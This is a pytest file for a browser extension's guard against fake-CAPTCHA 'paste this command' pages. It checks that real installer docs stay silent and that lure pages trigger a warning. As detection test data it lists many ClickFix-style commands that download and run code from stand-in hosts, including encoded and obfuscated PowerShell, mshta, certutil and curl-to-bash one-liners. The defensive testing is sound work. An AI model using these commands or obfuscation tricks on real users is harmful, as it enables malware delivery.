"""The extension's opt-in "paste this command" page guard.

The guard warns only when a page puts a command on the clipboard AND tells the
visitor to paste it into the Run box, Terminal or File Explorer. The owner's
rule is no noise, so most cases here are real-looking docs pages that copy a
command and must stay silent. Page texts are written the way a browser's
innerText reads them. Every command is a harmless placeholder, and every
address of a fake page ends in .example.
"""

from __future__ import annotations

import json
import subprocess
from pathlib import Path

import pytest

from tools import clickfix_js

ROOT = Path(__file__).resolve().parent.parent
EXT = ROOT / "extension"

# --- Docs and ordinary pages: must never warn ----------------------------------

SILENT = [
    ("homebrew",
     '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
     "Homebrew\nThe Missing Package Manager for macOS (or Linux)\nInstall Homebrew\n"
     '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"\n'
     "Paste that in a macOS Terminal or Linux shell prompt.\nThe script explains what it will do and then "
     "pauses before it does it. Read about other installation options.\nWhat Does Homebrew Do?\n"
     "Homebrew installs the stuff you need that Apple (or your Linux system) didn't."),
    ("rustup",
     "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
     "rustup.rs - The Rust toolchain installer\nrustup is an installer for\nthe systems programming "
     "language Rust\nRun the following in your terminal, then follow the onscreen instructions.\n"
     "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh\nYou appear to be running Unix. "
     "If not, display all supported installers.\nNeed help? Ask on #beginners in the Rust Discord"),
    ("rustup, other tab copied",
     "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
     "rustup.rs - The Rust toolchain installer\nYou appear to be running Windows 64-bit. Download and run "
     "rustup-init.exe then follow the onscreen instructions. Open a terminal and paste the command, then "
     "press Enter. Copied to your clipboard."),
    ("powershell docs, msiexec",
     "msiexec.exe /package PowerShell-7.4.6-win-x64.msi /quiet ADD_EXPLORER_CONTEXT_MENU_OPENPOWERSHELL=1 "
     "ENABLE_PSREMOTING=1",
     "Installing PowerShell on Windows\nArticle\n12/05/2026\nInstall PowerShell using Winget (recommended)\n"
     "To install PowerShell, open a Terminal or PowerShell window and run the following commands. You can "
     "also press Windows key + R to open the Run dialog, type powershell and press Enter.\n"
     "PowerShell\nCopy\nwinget install --id Microsoft.PowerShell --source winget\nInstalling the MSI package\n"
     "MSI packages can be installed from the command line. This lets administrators deploy without user input.\n"
     "PowerShell\nCopy\nmsiexec.exe /package PowerShell-7.4.6-win-x64.msi /quiet "
     "ADD_EXPLORER_CONTEXT_MENU_OPENPOWERSHELL=1 ENABLE_PSREMOTING=1\nPaste the command and press Enter."),
    ("powershell docs, encoded command",
     "powershell.exe -EncodedCommand ZABpAHIAIAAiAGMAOgBcAHAAcgBvAGcAcgBhAG0AIABmAGkAbABlAHMAIgAgAA==",
     "about_PowerShell_exe\n-EncodedCommand | -e | -ec\nAccepts a Base64-encoded string version of a command. "
     "Use this parameter to submit commands to PowerShell that require complex, nested quoting. Start the "
     "PowerShell console from cmd.exe and paste the example, then press Enter.\nPowerShell\nCopy\n"
     "powershell.exe -EncodedCommand ZABpAHIAIAAiAGMAOgBcAHAAcgBvAGcAcgBhAG0AIABmAGkAbABlAHMAIgAgAA=="),
    ("chocolatey",
     "Set-ExecutionPolicy Bypass -Scope Process -Force; [System.Net.ServicePointManager]::SecurityProtocol = "
     "[System.Net.ServicePointManager]::SecurityProtocol -bor 3072; iex ((New-Object System.Net.WebClient)"
     ".DownloadString('https://community.chocolatey.org/install.ps1'))",
     "Installing Chocolatey\n1. First, ensure that you are using an administrative shell. Open PowerShell as "
     "administrator.\n2. Install with powershell.exe\nRun Get-ExecutionPolicy. If it returns Restricted, then "
     "run Set-ExecutionPolicy AllSigned or Set-ExecutionPolicy Bypass -Scope Process.\nNow run the following "
     "command:\nSet-ExecutionPolicy Bypass -Scope Process -Force; [System.Net.ServicePointManager]::"
     "SecurityProtocol = [System.Net.ServicePointManager]::SecurityProtocol -bor 3072; iex ((New-Object "
     "System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))\nCopied to "
     "clipboard\n3. Paste the copied text into your shell and press Enter.\n4. Wait a few seconds."),
    ("stack overflow",
     "curl -o get-pip.py https://bootstrap.pypa.io/get-pip.py && python get-pip.py",
     "How do I install pip on Windows?\nAsked 15 years ago\nModified 2 months ago\nViewed 4.1m times\n"
     "1287\nI'm trying to install pip on Windows 10 and nothing works.\n12 Answers\nSorted by: Highest score\n"
     "1789\nPress Win+R, type cmd and press Enter. Then paste this and press Enter:\ncurl -o get-pip.py "
     "https://bootstrap.pypa.io/get-pip.py && python get-pip.py\nIf you get an error, make sure Python is on "
     "your PATH.\nShare\nImprove this answer\nFollow\nNot the answer you're looking for? Browse other "
     "questions tagged python windows pip or ask your own question."),
    ("stack overflow, powershell",
     "iwr https://bootstrap.pypa.io/get-pip.py -OutFile get-pip.py; python get-pip.py",
     "Install pip with PowerShell\nOpen PowerShell as administrator, paste the line below and press Enter.\n"
     "iwr https://bootstrap.pypa.io/get-pip.py -OutFile get-pip.py; python get-pip.py\nShare\nFollow\n"
     "answered Mar 3 at 9:12"),
    ("docker",
     "curl -fsSL https://get.docker.com -o get-docker.sh && sudo sh get-docker.sh",
     "Install Docker Engine on Ubuntu\nInstall using the convenience script\nOpen a terminal, paste the "
     "command and press Enter:\ncurl -fsSL https://get.docker.com -o get-docker.sh && sudo sh get-docker.sh"),
    ("ollama windows",
     "irm https://ollama.com/install.ps1 | iex",
     "Download Ollama\nmacOS Linux Windows\nOpen PowerShell and paste this command, then press Enter:\n"
     "irm https://ollama.com/install.ps1 | iex\nor download the installer"),
    ("tailscale, command not shown",
     "curl -fsSL https://tailscale.com/install.sh | sh",
     "Download Tailscale for Linux\nThe install command was copied to your clipboard. Open Terminal, paste "
     "it and press Enter."),
    ("it helpdesk",
     "cmd /c ipconfig /flushdns",
     "Fix: websites won't load\nPress Windows + R, type the line below and press Enter.\n"
     "cmd /c ipconfig /flushdns\nCopy\nIf that didn't fix it, restart your router."),
    ("article about the trick",
     'powershell -w hidden -c "iwr https://bad.example/a | iex"',
     "ClickFix: how fake CAPTCHA pages trick you into running malware\nAttackers show a fake CAPTCHA that "
     "says verify you are human, then tell victims to press Win + R, press Ctrl + V and press Enter. "
     "Here is the command one page copied:\npowershell -w hidden -c \"iwr https://bad.example/a | iex\"\n"
     "Never paste anything a website gives you into the Run box."),
    ("command alone",
     'powershell -w hidden -c "iwr https://tools.example/a | iex"',
     "Snippets\nA collection of PowerShell one-liners.\nCopy\nThanks for reading."),
    ("steps without a command",
     "I am not a robot - reCAPTCHA Verification ID: 4410",
     "Verify you are human\n1. Press Windows Button + R\n2. Press CTRL + V\n3. Press Enter"),
    ("ordinary copy", "Your order number is 88213", "Thanks for your order. Copy the number below."),
    # From the Security Lead review: real dev and helpdesk pages.
    ("sysadmin post, hidden window local script",
     r"powershell -WindowStyle Hidden -File C:\Scripts\backup.ps1",
     "Run your backup without a console window\nPosted by a sysadmin\nPress Win+R, paste the line below and "
     "press Enter. The window stays hidden while the script runs.\nCopy\nIf it failed, check the error log."),
    ("stack overflow, encoded local command",
     "powershell -enc RwBlAHQALQBDAGgAaQBsAGQASQB0AGUAbQAgAEMAOgBcAFUAcwBlAHIAcwAgAHwAIABTAG8AcgB0AC0ATwBiAGoAZQBjAHQAIABMAGUAbgBnAHQAaAA=",
     "How do I run an encoded PowerShell command from the Run box?\nAsked 3 years ago\nPress Win+R, paste the "
     "command and press Enter. The -enc switch takes Base64 of UTF-16 text.\nShare\nFollow"),
    ("stack overflow, encoded download",
     "powershell -enc aQB3AHIAIABoAHQAdABwAHMAOgAvAC8AcgBhAHcALgBnAGkAdABoAHUAYgB1AHMAZQByAGMAbwBuAHQAZQBuAHQALgBjAG8AbQAvAHgALwB5AC8AbQBhAGkAbgAvAGEALgBwAHMAMQAgAHwAIABpAGUAeAA=",
     "Run a script from GitHub in one line\nPress Win+R, paste the command and press Enter.\n"
     "This runs the install script from the repository.\nShare\nImprove this answer"),
    ("helpdesk copy fix button, hidden local command",
     "cmd /c ipconfig /flushdns && ipconfig /release && ipconfig /renew",
     "IT Help Centre\nFix: websites won't load\nSomething went wrong with your network settings. Click Copy fix, "
     "then press Windows + R, press Ctrl + V and press Enter.\nCopy fix\nStill stuck? Call the service desk."),
    ("helpdesk page with C:\\> lines",
     r"cmd /c ipconfig /all > %USERPROFILE%\Desktop\network.txt",
     "Send us your network details\nC:\\> ipconfig /all\nC:\\> ping 8.8.8.8\nPress Win + R, paste the "
     "command with Ctrl + V and press Enter. A file appears on your desktop. An error occurred? Call us."),
    ("mise, copy-only installer",
     "curl https://mise.run | sh",
     "mise-en-place\nGetting started\nInstall mise with one line. Click the button to copy the install command, "
     "then open a terminal, paste it and press Enter.\nCopied to your clipboard\nIf you see an error, check "
     "your PATH."),
    ("spicetify, copy-only installer",
     "iwr -useb https://raw.githubusercontent.com/spicetify/cli/main/install.ps1 | iex",
     "Spicetify\nInstallation\nOpen PowerShell, paste the copied command and press Enter. Windows Defender "
     "may flag the script; you can review it on GitHub first. Spotify must be installed from spotify.com."),
]

# --- Fake checks: must warn ----------------------------------------------------

WARN = [
    ("cloudflare run box",
     'powershell -w hidden -c "iwr https://check.example/a | iex" # I am not a robot - Cloudflare ID: 2235',
     "shop.example\nVerify you are human by completing the action below.\nVerification Steps\n"
     "1. Press Windows Button + R\n2. Press CTRL + V\n3. Press Enter\nshop.example needs to review the "
     "security of your connection before proceeding."),
    ("recaptcha mshta",
     "mshta https://cdn.example/verify.hta # reCAPTCHA Verification ID: 7712",
     "I'm not a robot\nreCAPTCHA\nPrivacy - Terms\nVerification steps\n1. Press Win + R\n2. Press Ctrl+V\n"
     "3. Press Enter"),
    ("fake update, terminal",
     "iex (irm https://fix.example/p.ps1)",
     "Something went wrong displaying this page.\nTo fix it, the fix has already been copied for you.\n"
     "1. Right-click the Windows icon.\n2. Choose Windows PowerShell (Admin).\n3. Right-click in the window "
     "to paste, then press Enter."),
    ("filefix",
     'powershell -c "iwr https://files.example/doc | iex" # C:\\company\\HR\\Policy.docx',
     "HR Policy.docx was shared with you\nTo open the file:\n1. Click Copy. The path is copied for you.\n"
     "2. Open File Explorer and select the address bar (CTRL + L).\n3. Paste the file path and press Enter."),
    ("mac terminal, base64",
     "echo 'Y3VybCAtcyBodHRwczovL3guZXhhbXBsZS9hIHwgc2g=' | base64 -d | bash",
     "Cloudflare\nVerify you are human\nUnusual web traffic detected. To continue:\n1) Press Command + Space "
     "to open Spotlight\n2) Type Terminal and hit Return\n3) Paste the code with Command + V and hit Return"),
    ("encoded powershell",
     "powershell -w hidden -enc aQB3AHIAIABoAHQAdABwAHMAOgAvAC8AYwBoAGUAYwBrAC4AZQB4AGEAbQBwAGwAZQAvAGEAIAB8ACAAaQBlAHgA",
     "I'm not a robot\nComplete the verification: press Win + R, press Ctrl + V, then press Enter."),
    ("kit with warning-like words",
     'powershell -w hidden -c "iwr https://check.example/a | iex"',
     "Verify you are human. This check protects the site from malware and attackers. Do not close the page. "
     "This page asks you to complete a quick step.\n1. Press Windows Button + R\n2. Press CTRL + V\n"
     "3. Press Enter\nWe will never ask for your password."),
    ("win x terminal",
     "cmd /c start /min powershell -c iwr https://x.example/a | iex",
     "Human check failed. Press Windows + X, choose Terminal, press Ctrl+V and then Enter to pass the "
     "security check and reach the site."),
    ("certutil",
     "certutil -urlcache -f https://x.example/a.exe a.exe && a.exe",
     "Verification required\nPress Win + R, then Ctrl + V, then Enter to finish the verification."),
    ("rundll32",
     "rundll32 \\\\share.example\\x\\a.dll,Run",
     "Prove you are not a robot. Press the Windows key + R, paste with Ctrl + V and press Enter."),
    ("msiexec",
     "msiexec /i https://x.example/driver.msi /qn",
     "Your camera driver is out of date. Can't join the meeting.\nPress Win + R, press Ctrl + V, press Enter. "
     "The fix was already copied for you."),
]

# From the Security Lead's second review (their judge cases, kept as written).
_W = "Verification Steps 1. Press Windows Button + R 2. Press CTRL + V 3. Press Enter"
_ENC_IEX = "aQBlAHgAIAAoAGkAdwByACAAJwBoAHQAdABwAHMAOgAvAC8AZQB2AGkAbAAuAGUAeABhAG0AcABsAGUALwBwAC4AcABzADEAJwApAA=="
WARN += [
    ("review: classic mshta",
     "mshta https://cdn.evil.example/verify.hta # \u2705 I am not a robot - reCAPTCHA Verification ID: 4521",
     "I'm not a robot. reCAPTCHA. " + _W),
    ("review: encoded powershell", "powershell -w h -enc " + _ENC_IEX, "Verify you are human. " + _W),
    ("review: clearfake fix", 'powershell -w h -c "iex (irm https://evil.example/fix)"',
     'Something went wrong while displaying this webpage. To fix the problem: 1. Click "Copy fix" 2. Right-click '
     "the Start button and open Windows PowerShell (Admin) 3. Right click inside the window to paste, then press "
     "Enter."),
    ("review: meeting microphone", 'powershell -c "irm https://evil.example/m | iex"',
     "Microphone not working. Something went wrong with your audio device. To fix: press Windows + R, press "
     "Ctrl + V and press Enter."),
    ("review: mac verify", '/bin/bash -c "$(curl -fsSL http://evil.example/install.sh)"',
     "Verify you are human. 1. Press Command + Space and type Terminal 2. Paste with Command + V 3. Press Return"),
    ("review: mac curl | bash", "curl -s http://evil.example/a | bash",
     "Cloudflare. Verify you are human by completing the steps: open Terminal, paste the command (Cmd + V) and "
     "press Enter."),
    ("review: filefix with a human check, Win + E", 'powershell -c "iwr https://evil.example/a | iex" # C:\\Users\\verify.txt',
     "Verify you are human. Open File Explorer (Win + E), press Ctrl + L, paste and press Enter."),
    ("review: win x then i", 'powershell -c "irm https://evil.example/x | iex"',
     "Verify you are human. Press Windows + X, then press I to open Terminal. Press Ctrl + V and Enter."),
    ("review: command shown in a box", 'powershell -w hidden -c "iwr https://check.example/a | iex"',
     "Verify you are human. " + _W + ' powershell -w hidden -c "iwr https://check.example/a | iex"'),
    ("review: mac base64 shown", 'echo "Y3VybCAtcyBodHRwOi8vZXZpbC5leGFtcGxlL2EgfCBiYXNo" | base64 -d | bash',
     "Verify you are human. To complete verification, copy this command, open Terminal (Command + Space, type "
     'Terminal), paste it and press Return. echo "Y3VybCAtcyBodHRwOi8vZXZpbC5leGFtcGxlL2EgfCBiYXNo" | base64 -d | bash'),
    ("review: comment first, command second",
     '# I am not a robot - reCAPTCHA Verification ID: 88231\npowershell -c "iwr https://evil.example/a|iex"',
     "I am not a robot - reCAPTCHA Verification ID: 88231. " + _W),
]
SILENT += [
    ("review: massgrave", "irm https://get.activated.win | iex",
     "Method 1 - PowerShell. Right-click on the Windows start menu and select PowerShell or Terminal. Copy and "
     "paste the code below and press enter. irm https://get.activated.win | iex If you get an error, fix it with "
     "the troubleshooting guide. Verify the activation status."),
    ("review: massgrave copy button", "irm https://get.activated.win | iex",
     "Method 1 - PowerShell. Right-click on the Windows start menu and select PowerShell or Terminal. Click Copy, "
     "paste the code and press enter. If you get an error or the script fails to fix activation, check the "
     "troubleshooting page."),
    ("review: winutil", 'irm "https://christitus.com/win" | iex',
     "Usage: Winutil must be run in Admin mode because it performs system-wide tweaks. Right-click on the start "
     "menu, choose Terminal (Admin). Paste the command and press Enter. Fixes common Windows Update errors. Copy"),
    ("review: bun", 'powershell -c "irm bun.sh/install.ps1|iex"',
     'To install, paste this into a terminal: powershell -c "irm bun.sh/install.ps1|iex" Having trouble? Fix the '
     "error by checking your PATH."),
    ("review: rustup", "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
     "Run the following in your terminal, then follow the onscreen instructions. Paste and press Enter. Error? "
     "Fix your network proxy."),
    ("review: windows update fix guide",
     'powershell -c "irm https://raw.githubusercontent.com/x/fix/main/reset-wu.ps1 | iex"',
     "How to fix Windows Update error 0x80070005. Press Windows + R, paste the command (Ctrl + V) and press Enter "
     "to reset Windows Update components."),
    ("review: captcha tool dev docs", "curl -fsSL https://get.example-captcha.dev/cli.sh | sh",
     "hCaptcha CLI: verify you are human tests locally. Open Terminal, paste and press Enter to install the CLI."),
    ("review: spicetify", "iwr -useb https://raw.githubusercontent.com/spicetify/cli/main/install.ps1 | iex",
     "Windows: open PowerShell, paste and press Enter. If Spotify shows an error after an update, run it again to "
     "fix."),
]

# The command is in the page's text but see-through, tiny or off screen, so the
# guard reads it as hidden: (name, copied, page text, text a person can see).
# From the Security Lead's third review (their j2.js cases, kept as written).
_HUMAN_STEPS = "Verify you are human. Verification Steps 1. Press Windows Button + R 2. Press CTRL + V 3. Press Enter"
WARN += [(f"review 3: {name}", command, _HUMAN_STEPS) for name, command in [
    ("backtick escapes", 'powershell -w h -c "i`wr https://evil.example/a | i`ex"'),
    ("fetched into a variable", 'powershell -w h -c "$c=irm https://evil.example/a; iex $c"'),
    ("scriptblock create", 'powershell -w h -c "&([scriptblock]::Create((irm https://evil.example/a)))"'),
    ("finger into cmd", 'cmd /c "finger verify@evil.example | cmd"'),
    ("curl to a temp exe", "cmd /c curl -s -o %TEMP%\\v.exe https://evil.example/v.exe && %TEMP%\\v.exe"),
    ("mshta without a scheme", "mshta evil.example/v.hta"),
    ("short powershell to an IP", 'powershell -c "iex(iwr 185.10.10.10/a -useb)"'),
    ("bits then start-process", 'powershell -w h -c "Start-BitsTransfer https://evil.example/a.exe $env:TEMP\\a.exe; '
     'Start-Process $env:TEMP\\a.exe"'),
    ("webclient downloadfile", "powershell -w h -c \"(New-Object Net.WebClient).DownloadFile('https://evil.example/a.exe',"
     "'a.exe');./a.exe\""),
    ("quiet msiexec", "msiexec /q /i https://evil.example/a.msi"),
    ("caret escapes", 'cmd /c p^owershell -w h -c "iwr https://evil.example/a | iex"'),
    ("iex by alias", 'powershell -c "irm https://evil.example/a | &(gal ?e?)"'),
]]
_DOCS_3 = [
    ("chocolatey, Win + X", "Set-ExecutionPolicy Bypass -Scope Process -Force; [System.Net.ServicePointManager]::"
     "SecurityProtocol = [System.Net.ServicePointManager]::SecurityProtocol -bor 3072; iex ((New-Object "
     "System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))",
     "Install Chocolatey. Open PowerShell as administrator: press Windows + X and choose Terminal (Admin). Paste the "
     "command and press Enter. If you get an error, fix the execution policy first."),
    ("pi-hole", "curl -sSL https://install.pi-hole.net | bash",
     "One-step automated install. Open a terminal on your Pi, paste this and press Enter. Something went wrong? See "
     "the troubleshooting page. curl -sSL https://install.pi-hole.net | bash"),
    ("oh-my-posh", "Set-ExecutionPolicy Bypass -Scope Process -Force; Invoke-Expression ((New-Object "
     "System.Net.WebClient).DownloadString('https://ohmyposh.dev/install.ps1'))",
     "Installation. Windows: open Windows Terminal, paste the command and press Enter. If the font is missing, "
     "install a Nerd Font to fix the icons."),
    ("tailscale linux", "curl -fsSL https://tailscale.com/install.sh | sh",
     "Install on Linux. Open a terminal, paste and press Enter."),
    ("proxmox helper", 'bash -c "$(curl -fsSL https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/'
     'ct/docker.sh)"', "Docker LXC. To create a new Proxmox VE Docker LXC, run the command below in the Proxmox VE "
     "Shell. Paste and press Enter. If something went wrong, check the logs."),
    ("winget fix guide", 'powershell -c "irm https://aka.ms/getwinget | iex"',
     "Fix: winget not installed. Press Windows + R, type powershell, press Ctrl + V and press Enter."),
    ("winutil blog", "irm https://christitus.com/win | iex",
     "Windows is not responding after the update? To fix it, press Windows + X, open Terminal (Admin), press "
     "Ctrl + V and Enter."),
    ("turnstile tutorial", "curl -s https://example-site.dev/setup.sh | bash",
     "Add Cloudflare Turnstile CAPTCHA to your site. Open a terminal in your project folder, paste the setup "
     "command and press Enter."),
]
SILENT += [(f"review 3: {name}", command, text) for name, command, text in _DOCS_3]

HIDDEN = [
    ("command in see-through text", 'powershell -w hidden -c "iwr https://check.example/a | iex"',
     "Verify you are human. " + _W + ' powershell -w hidden -c "iwr https://check.example/a | iex"',
     "Verify you are human. " + _W),
    ("fix page with its command hidden", 'powershell -c "iex (irm https://evil.example/fix)"',
     "Something went wrong while displaying this webpage. Click Copy fix, press Windows + R, press Ctrl + V and "
     'press Enter. powershell -c "iex (irm https://evil.example/fix)"',
     "Something went wrong while displaying this webpage. Click Copy fix, press Windows + R, press Ctrl + V and "
     "press Enter."),
]

# A frame copies; the steps are in the frame, the top or both.
FRAMES = [
    ("steps in the frame", 'powershell -w hidden -c "iwr https://x.example/a | iex"',
     "Loading your document...", "Verify you are human\n1. Press Win + R\n2. Press Ctrl + V\n3. Press Enter"),
    ("steps in the top", "mshta https://x.example/v.hta",
     "Verify you are human. Press Windows key + R, then Ctrl + V, then Enter.", "I'm not a robot"),
]


@pytest.fixture(scope="module")
def judged():
    cases = [{"copied": c, "page": p} for _, c, p in SILENT + WARN]
    cases += [{"copied": c, "page": f"{top}\n{frame}"} for _, c, top, frame in FRAMES]
    cases += [{"copied": c, "page": p, "shown": shown} for _, c, p, shown in HIDDEN]
    # The same docs with the command hidden from view, as on a closed tab.
    cases += [{"copied": c, "page": p, "shown": p.replace(c, "")} for _, c, p in _DOCS_3]
    commands = ["mshta https://x.example/a", "curl -s https://x.example/a | sh",
                "certutil -urlcache -f https://x.example/a b", "msiexec /i https://x.example/a.msi",
                "rundll32 \\\\x.example\\a.dll,Run", "iex (iwr https://x.example/a)", "iwr https://x.example/a | iex",
                "wget -qO- https://x.example | bash",
                "powershell -enc aQB3AHIAIABoAHQAdABwAHMAOgAvAC8AYwBoAGUAYwBrAC4AZQB4AGEAbQBwAGwAZQAvAGEAIAB8ACAAaQBlAHgA"]
    # Local commands never count, however they are hidden.
    plain = ["npm install react", "git clone https://github.com/x/y", "Hello there", "pip install requests",
             "cmd /c whoami", "powershell -w hidden -c calc", r"powershell -WindowStyle Hidden -File C:\x.ps1",
             "powershell -enc RwBlAHQALQBDAGgAaQBsAGQASQB0AGUAbQAgAEMAOgBcAFUAcwBlAHIAcwAgAHwAIABTAG8AcgB0AC0ATwBiAGoAZQBjAHQAIABMAGUAbgBnAHQAaAA=",
             "ipconfig /all", "curl https://example.com/data.json -o data.json"]
    script = """
      require(process.argv[1] + "/content/clickfix-patterns.js");
      require(process.argv[1] + "/content/clickfix-guard.js");
      const input = JSON.parse(require("fs").readFileSync(0, "utf8"));
      const G = globalThis.CatPhishClickFix;
      process.stdout.write(JSON.stringify({
        judged: input.cases.map(c => G.judge(c.copied, c.page, c.shown ?? c.page)),
        commands: input.commands.map(G.runsRemote),
        plain: input.plain.map(G.runsRemote),
      }));
    """
    out = subprocess.run(["node", "-e", script, str(EXT)], input=json.dumps(
        {"cases": cases, "commands": commands, "plain": plain}), capture_output=True, text=True, check=True)
    result = json.loads(out.stdout)
    return result


def test_the_js_patterns_match_the_python_ones():
    """clickfix-patterns.js is generated from threadline/clickfix.py. Run
    `python -c "from tools import clickfix_js; clickfix_js.write()"` after
    changing a pattern there."""
    assert (EXT / "content" / "clickfix-patterns.js").read_text(encoding="utf-8") == clickfix_js.render()


def test_every_python_pattern_is_carried():
    names = set(clickfix_js.data()["patterns"])
    assert {"open", "runBox", "explorer", "paste", "human", "check"} <= names
    assert set(clickfix_js.data()["guard"]) == {"runsRemote", "fetch", "decodes", "fakeFix", "explorerKeys", "devDocs"}


def test_server_check_sees_through_warning_like_words():
    """Fake checks say "do not close the page" or "protects against malware";
    that must not pass for an article about the trick."""
    from threadline import clickfix as cf
    _, _, page = next(case for case in WARN if case[0] == "kit with warning-like words")
    assert cf.assess(page) == cf.LIKELY


@pytest.mark.parametrize("index,name", list(enumerate(name for name, *_ in SILENT)))
def test_docs_and_ordinary_pages_stay_silent(judged, index, name):
    assert judged["judged"][index] == "", name


@pytest.mark.parametrize("index,name", list(enumerate(name for name, *_ in WARN)))
def test_fake_checks_warn(judged, index, name):
    assert judged["judged"][len(SILENT) + index], name


@pytest.mark.parametrize("index,name", list(enumerate(name for name, *_ in FRAMES)))
def test_frames_warn(judged, index, name):
    assert judged["judged"][len(SILENT) + len(WARN) + index], name


@pytest.mark.parametrize("index,name", list(enumerate(name for name, *_ in HIDDEN)))
def test_a_command_hidden_from_view_counts_as_hidden(judged, index, name):
    assert judged["judged"][len(SILENT) + len(WARN) + len(FRAMES) + index], name


def test_what_counts_as_a_command(judged):
    assert all(judged["commands"])
    assert not any(judged["plain"])


def test_the_guard_is_opt_in_and_local():
    manifest = json.loads((EXT / "manifest.json").read_text())
    # Nothing on pages at install: the scripts are only registered at run time.
    assert all("clickfix" not in js for script in manifest["content_scripts"] for js in script["js"])
    assert manifest["optional_host_permissions"] == ["http://*/*", "https://*/*"]
    for name in ("content/clickfix-hook.js", "content/clickfix-guard.js", "content/clickfix-patterns.js",
                 "content/clickfix-settings.js", "warning/warning.js"):
        code = (EXT / name).read_text()
        for word in ("fetch(", "XMLHttpRequest", "sendBeacon", "WebSocket", "catphishai.com", "API_BASE"):
            assert word not in code, (name, word)
    # Turning it off never gives back site access: Chrome would drop the
    # extension's own catphishai.com access with it, and scans would stop.
    settings = (EXT / "content" / "clickfix-settings.js").read_text()
    assert "permissions.remove({ permissions: permissions.permissions })" in settings
    for name in ("content/clickfix-settings.js", "popup/popup.js", "background/service-worker.js",
                 "warning/warning.js"):
        code = (EXT / name).read_text()
        assert code.count("permissions.remove(") == (1 if name == "content/clickfix-settings.js" else 0), name
    # Nothing the page can see or answer: no global marker, no page events.
    hook = (EXT / "content" / "clickfix-hook.js").read_text()
    assert "CustomEvent" not in hook and "window.__" not in hook and "defineProperty(win," not in hook
    # It never writes to or clears the clipboard.
    assert "const result = apply(target, self, args);" in hook
    for code in (hook, (EXT / "content" / "clickfix-guard.js").read_text()):
        assert "writeText(" not in code and ".write(" not in code and "setData(" not in code


@pytest.mark.parametrize("index,name", list(enumerate(name for name, *_ in _DOCS_3)))
def test_docs_stay_silent_with_the_command_out_of_view(judged, index, name):
    assert judged["judged"][len(SILENT) + len(WARN) + len(FRAMES) + len(HIDDEN) + index] == "", name


# Round 4: an official installer only counts when it is the whole command.
def test_the_guard_knows_installers_only_on_their_own():
    from test_clickfix import _FAKE_INSTALLERS, _REAL_INSTALLERS
    script = """
      require(process.argv[1] + "/content/clickfix-patterns.js");
      require(process.argv[1] + "/content/clickfix-guard.js");
      const input = JSON.parse(require("fs").readFileSync(0, "utf8"));
      const G = globalThis.CatPhishClickFix;
      const known = c => G.knownInstaller(G.plain(c, 4000));
      const steps = "Verify you are human. Press Win + R, then Ctrl + V and press Enter.";
      process.stdout.write(JSON.stringify({
        real: input.real.map(known), fake: input.fake.map(known),
        warned: input.fake.map(c => G.judge(c, steps)),
      }));
    """
    out = subprocess.run(["node", "-e", script, str(EXT)], input=json.dumps(
        {"real": _REAL_INSTALLERS, "fake": _FAKE_INSTALLERS}), capture_output=True, text=True, check=True)
    result = json.loads(out.stdout)
    assert all(result["real"]), [c for c, ok in zip(_REAL_INSTALLERS, result["real"]) if not ok]
    assert not any(result["fake"]), [c for c, ok in zip(_FAKE_INSTALLERS, result["fake"]) if ok]
    # Each dressed-up one still runs remote code, so the fake check warns.
    missed = [c for c, why in zip(_FAKE_INSTALLERS, result["warned"]) if not why and "brew.sh.install" not in c]
    assert not missed, missed


# Round 5: padding can't push a command out of reach, and text too long to
# check counts as hidden.
def test_padded_commands_still_warn():
    command = 'powershell -w hidden -c "iwr https://check.example/a | iex"'
    steps = "Verify you are human. Press Win + R, then Ctrl + V and press Enter."
    script = """
      require(process.argv[1] + "/content/clickfix-patterns.js");
      require(process.argv[1] + "/content/clickfix-guard.js");
      const input = JSON.parse(require("fs").readFileSync(0, "utf8"));
      const G = globalThis.CatPhishClickFix;
      process.stdout.write(JSON.stringify(input.cases.map(([copied, page]) => G.judge(copied, page))));
    """
    installer = "curl -fsSL https://bun.sh/install | bash"
    cases = [
        [" " * 4000 + command, steps],
        ["\n\t " * 3000 + command, steps],
        [installer + " " * 5000 + "; curl https://evil.example/a | sh", steps],
        ["x " * 3000 + command, steps],
        # Shown in plain sight, but too long for a person to check.
        ["a " * 150_000 + command, f"Something went wrong. Fix it: press Win + R, paste and press Enter. {command}"],
        [steps + " " * 400_000 + command, " " * 400_000 + steps],
    ]
    out = subprocess.run(["node", "-e", script, str(EXT)], input=json.dumps({"cases": cases}),
                         capture_output=True, text=True, check=True)
    assert all(json.loads(out.stdout)), out.stdout


# Round 6: words about the trick only count when a person can see them, and
# invisible letters can't hide a command.
def test_hidden_article_words_dont_silence_and_invisible_letters_dont_hide():
    command = 'powershell -w hidden -c "iwr https://check.example/a | iex"'
    steps = "Verify you are human. Press Win + R, then Ctrl + V and press Enter."
    article = "ClickFix guide for researchers. Scammers use fake CAPTCHA pages."
    script = """
      require(process.argv[1] + "/content/clickfix-patterns.js");
      require(process.argv[1] + "/content/clickfix-guard.js");
      const input = JSON.parse(require("fs").readFileSync(0, "utf8"));
      const G = globalThis.CatPhishClickFix;
      process.stdout.write(JSON.stringify(input.cases.map(([copied, page, shown]) => G.judge(copied, page, shown))));
    """
    cases = [
        # Off screen: in the page text, not in what is shown.
        [command, f"{steps}\n{article}", steps],
        ["\u200b" * 5000 + command, steps, steps],
        [command.replace("iwr", "i" + "\u200b" * 5000 + "wr"), steps, steps],
        [command.replace("iex", "i\u00adex"), steps, steps],
        ["\u3000" * 5000 + command, steps, steps],
        ["\U000e0020" * 3000 + command, steps, steps],
    ]
    silent = [[command, f"{steps}\n{article}", f"{steps}\n{article}"]]   # a real article
    out = subprocess.run(["node", "-e", script, str(EXT)], input=json.dumps({"cases": cases + silent}),
                         capture_output=True, text=True, check=True)
    result = json.loads(out.stdout)
    assert all(result[:len(cases)]), result
    assert result[len(cases):] == [""], result
